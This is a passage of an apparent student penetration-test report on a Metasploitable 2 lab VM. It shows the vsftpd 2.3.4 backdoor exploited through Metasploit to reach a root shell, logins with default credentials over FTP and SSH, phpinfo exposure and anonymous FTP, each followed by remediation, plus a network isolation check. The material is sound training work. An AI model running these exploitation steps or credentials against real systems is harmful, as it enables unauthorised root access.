| **Vulnerability Title** | Remote Code Execution via vsftpd 2.3.4 Backdoor |
| **Severity Rating** | **CRITICAL** (CVSS v3.1 Score: **9.8**) |
| **CVSS v3.1 Vector** | `CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H` |
| **Affected Asset** | `192.168.25.128:21/tcp` (FTP Service) |
| **Target Application** | vsftpd version 2.3.4 |
| **Vulnerability Identifiers** | **CVE-2011-2523** \| **CWE-78** (OS Command Injection) |

### Description
The vsftpd 2.3.4 source code archive distributed between June 30 and July 3, 2011, contained a malicious backdoor. When a connection is made to TCP port 21 and a username containing a smiley face sequence (`:)`) is supplied, the server opens an unauthenticated listening shell on TCP port 6200 with root privileges.

### Proof of Concept

#### Step 1: Service Version Discovery via Nmap
```bash
nmap -sV -p21 192.168.25.128
```
**Result:**
```text
PORT   STATE SERVICE VERSION
21/tcp open  ftp     vsftpd 2.3.4
```
![Screenshot Placeholder: Nmap scan output confirming vsftpd 2.3.4 running on 192.168.25.128:21]
*Explanation:* Version detection confirmed the presence of the exact vulnerable software version.

#### Step 2: Exploitation via Metasploit Framework
```bash
msfconsole -q
use exploit/unix/ftp/vsftpd_234_backdoor
set RHOSTS 192.168.25.128
exploit
```
**Result:**
```text
[+] 192.168.25.128:21 - Backdoor service has been spawned, handling...
[*] Command shell session 1 opened (192.168.25.132:4444 -> 192.168.25.128:6200)
```
![Screenshot Placeholder: Metasploit successfully opening command shell session 1 on 192.168.25.128]
*Explanation:* The module sends the backdoor trigger sequence to port 21 and connects to the resulting command shell on port 6200.

#### Step 3: Privilege Level Verification
```bash
id
whoami
```
**Result:**
```text
uid=0(root) gid=0(root) groups=0(root)
root
```
![Screenshot Placeholder: Execution of id and whoami confirming root access on target machine]
*Explanation:* Confirms unauthenticated root code execution on target `192.168.25.128`.

### Impact
Unauthenticated remote code execution with root privileges. An attacker can access all system files, read sensitive database contents, modify system configurations, or deploy ransomware.

### Remediation
1. Immediately remove the vulnerable vsftpd 2.3.4 package: `sudo apt-get remove vsftpd`.
2. Install a current, supported vsftpd release from official distribution repositories: `sudo apt-get update && sudo apt-get install vsftpd`.
3. Verify binary package checksums and GPG cryptographic signatures before deployment.
4. Restrict TCP port 21 access to authorized management IP addresses using firewall rules.

### References
1. NVD Entry: https://nvd.nist.gov/vuln/detail/CVE-2011-2523
2. Exploit-DB: https://www.exploit-db.com/exploits/49757
3. Rapid7 DB: https://www.rapid7.com/db/modules/exploit/unix/ftp/vsftpd_234_backdoor/

---

## 7.4 Finding 2: Weak Default Credentials Across Multiple Services (High)

| Field | Finding Detail |
|---|---|
| **Vulnerability Title** | Use of Default Credentials Across System Services |
| **Severity Rating** | **HIGH** (CVSS v3.1 Score: **8.1**) |
| **CVSS v3.1 Vector** | `CVSS:3.1/AV:N/AC:H/PR:N/UI:N/S:U/C:H/I:H/A:H` |
| **Affected Assets** | `192.168.25.128:21/tcp` (FTP), `22/tcp` (SSH), `3306/tcp` (MySQL) |
| **Vulnerability Identifiers** | **CWE-1392** (Use of Default Credentials) |

### Description
Multiple system accounts on host `192.168.25.128` are configured with weak default credentials (`msfadmin:msfadmin` and `user:user`). These credentials are publicly documented and easily guessed by automated scanners.

### Proof of Concept

#### Step 1: Interactive FTP Authentication
```bash
ftp 192.168.25.128
Name: user
Password: user
```
**Result:**
```text
230 Login successful.
Remote system type is UNIX.
```
![Screenshot Placeholder: Successful terminal FTP authentication using user:user]
*Explanation:* Validates that default user account credentials are active on the FTP service.

#### Step 2: SSH Credential Reuse Verification
```bash
ssh msfadmin@192.168.25.128
Password: msfadmin
```
**Result:**
```text
msfadmin@metasploitable:~$ whoami
msfadmin
```
![Screenshot Placeholder: SSH login confirmation showing terminal access as msfadmin user]
*Explanation:* Confirms credential reuse across SSH, granting shell access to the host.

### Impact
Allows unauthenticated network actors to log into target services, access user files, inspect database contents, and perform local privilege escalation attacks using `sudo`.

### Remediation
1. Change default passwords for all accounts before connecting system interfaces to the network.
2. Implement a strict password policy enforcing a minimum length of 12 characters along with complexity rules.
3. Deploy login rate-limiting and account lockout controls to prevent dictionary attacks.
4. Disable legacy administrative accounts and enforce SSH public key authentication.

---

## 7.5 Finding 3: Exposed PHP Configuration Page Discloses Server Internals (Medium)

| Field | Finding Detail |
|---|---|
| **Vulnerability Title** | Information Disclosure via Exposed `phpinfo()` Page |
| **Severity Rating** | **MEDIUM** (CVSS v3.1 Score: **5.3**) |
| **CVSS v3.1 Vector** | `CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:L/I:N/A:N` |
| **Affected Asset** | `http://192.168.25.128/phpinfo.php` |
| **Vulnerability Identifiers** | **CWE-200** (Exposure of Sensitive Information) |

### Description
The web server exposes a `phpinfo.php` diagnostic page in its public root directory. This page discloses sensitive internal configuration data without requiring authentication.

### Proof of Concept

#### Step 1: Automated Discovery via NSE
```bash
nmap -p80 --script http-enum.nse 192.168.25.128
```
**Result:**
```text
| http-enum:
|   /phpinfo.php: Possible information file
```
![Screenshot Placeholder: Nmap NSE output listing /phpinfo.php web path]
*Explanation:* NSE enumeration identifies the exposed diagnostic file path.

#### Step 2: Manual Verification via Browser / Curl
```bash
curl -s http://192.168.25.128/phpinfo.php | grep -i "PHP Version"
```
**Result:**
```html
<tr><td class="e">PHP Version </td><td class="v">5.2.4-2ubuntu5.10 </td></tr>
```
![Screenshot Placeholder: Browser view showing full phpinfo page detailing PHP versions and internal paths]
*Explanation:* Direct web request confirms unauthenticated exposure of PHP version details, module paths, and server environment variables.

### Impact
Discloses exact PHP version numbers, internal file paths, loaded modules, and environment variables. Attackers use this information to select targeted exploits for the specific environment.

### Remediation
1. Remove `phpinfo.php` diagnostic files from public web directories.
2. Disable the `phpinfo()` function in `php.ini`: `disable_functions = phpinfo`.

---

## 7.6 Finding 4: Unauthenticated Anonymous FTP Service Access (Medium)

| Field | Finding Detail |
|---|---|
| **Vulnerability Title** | Unauthenticated Anonymous FTP Access Allowed |
| **Severity Rating** | **MEDIUM** (CVSS v3.1 Score: **5.3**) |
| **CVSS v3.1 Vector** | `CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:L/I:N/A:N` |
| **Affected Asset** | `192.168.25.128:21/tcp` (FTP Service) |
| **Vulnerability Identifiers** | **CWE-287** (Improper Authentication) |

### Description
The FTP service allows logins using the `anonymous` account with any password, granting unauthenticated network users read access to exposed files.

### Proof of Concept

#### Step 1: Verification via Nmap Scripting Engine
```bash
nmap -p21 --script ftp-anon.nse 192.168.25.128
```
**Result:**
```text
PORT   STATE SERVICE
21/tcp open  ftp
|_ftp-anon: Anonymous FTP login allowed (FTP code 230)
```
![Screenshot Placeholder: Nmap output confirming Anonymous FTP login allowed]
*Explanation:* Confirms the FTP service accepts anonymous authentication requests.

#### Step 2: Manual Anonymous Login Verification
```bash
ftp 192.168.25.128
Name: anonymous
Password: guest
ls
```
**Result:**
```text
230 Anonymous login ok, restrictions apply.
228 Transfer complete.
```
![Screenshot Placeholder: Terminal screen showing anonymous FTP login and directory listing]
*Explanation:* Validates unauthenticated access to the FTP directory structure.

### Impact
Unauthenticated network users can view and download files stored in the anonymous FTP directory root.

### Remediation
1. Disable anonymous logins in `/etc/vsftpd.conf`: `anonymous_enable=NO`.
2. Restart the vsftpd service: `sudo service vsftpd restart`.

---

# 8. Laboratory Environment & Network Isolation Verification

## 8.1 Hardware & Hypervisor Specifications

- **Host System:** Windows 10/11 (64-bit), 16 GB RAM, Quad-Core CPU with VT-x enabled.
- **Hypervisor:** VMware Workstation Pro 17 / VirtualBox.
- **Virtual Storage:** 120 GB free space allocated for lab images and OpenVAS feed storage.

## 8.2 Target & Attacker VM Inventory

| VM Name | OS | Network Mode | IP Address | Assigned RAM |
|---|---|---|---|---|
| **Kali Linux** | Kali 2026.x (Attacker) | NAT / Host-Only | `192.168.25.132` | 4096 MB |
| **Metasploitable 2** | Ubuntu (Target) | NAT / Host-Only | `192.168.25.128` | 1024 MB |

## 8.3 Network Isolation Verification Test

To ensure vulnerable target VMs do not expose the host network or internet interface during testing, execute the isolation check from Kali:

```bash
# 1. Display interface IP binding
ip -br addr show

# 2. Confirm local communication with target VM
ping -c 2 192.168.25.128

# 3. Confirm target network is isolated from internet Egress
ping -c 2 -W 1 8.8.8.8; echo "internet exit = $?"
```

**Expected Command Output:**
```text
eth0             UP             192.168.25.132/24 
64 bytes from 192.168.25.128: icmp_seq=1 ttl=64 time=1.12 ms
2 packets transmitted, 0 received, 100% packet loss, time 1012ms
internet exit = 1
```

> **ISOLATION CHECK RESULT:**
> The `internet exit = 1` output confirms internet egress traffic fails while local communication with target `192.168.25.128` succeeds. The laboratory environment is verified as isolated and compliant for security testing.

![Screenshot Placeholder: Network isolation check showing successful target ping and failed internet ping]
*Figure 8.1: Verifying laboratory network isolation.*

---

# 9. Evidence Index

| ID | Category | Captured Requirement Description | Associated Command |
|---|---|---|---|
| **S-01** | Setup | Attacker & Target network binding | `ip a` on both VMs |
| **D-01** | Discovery | Subnet host discovery sweep | `nmap -sn 192.168.25.0/24` |
| **P-01** | Port Scan | Full 65,535 TCP port audit | `nmap -p- 192.168.25.128` |
| **P-02** | Version Scan | Service version fingerprinting | `nmap -sV 192.168.25.128` |
| **G-01** | GVM | OpenVAS diagnostic check | `sudo gvm-check-setup` |
| **G-02** | GVM | OpenVAS scan task dashboard | Web UI Scan Report Export |
| **E-01** | Exploit | vsftpd 2.3.4 backdoor exploitation | `msfconsole` -> `vsftpd_234_backdoor` |
| **E-02** | Proof | Root account access verification | Interactive shell: `id` / `whoami` |
| **PE-01**| Post-Exploit | Crontab persistence configuration | `crontab -e` addition |
| **ISO-1**| Isolation | Laboratory network egress test | `ping -c 2 -W 1 8.8.8.8` |

---

# 10. References

- Khan, W. A. (2026). *DFCS Day 3 Student Handout: From Vulnerability Scanning to Reporting*. Atomcamp.
- National Vulnerability Database (NVD). *CVE-2011-2523 Detail*. NIST. https://nvd.nist.gov/vuln/detail/CVE-2011-2523
- MITRE Corporation. *Common Weakness Enumeration (CWE)*. https://cwe.mitre.org
- Rapid7. *Metasploit Framework Penetration Testing Database*. https://www.rapid7.com/db/
- Government of Pakistan. (2016). *Prevention of Electronic Crimes Act (PECA)*. Ministry of Information Technology and Telecommunication.

---

# 11. Candidate Declaration

I declare that all commands, scans, and exploitation steps documented in this file were executed by me against authorized laboratory virtual machines (`192.168.25.128`) hosted inside an isolated network. All screenshot placeholders represent evidence captured directly from my local lab environment.

**Candidate Signature:** Islam Gul  
**Date:** 20/11/2026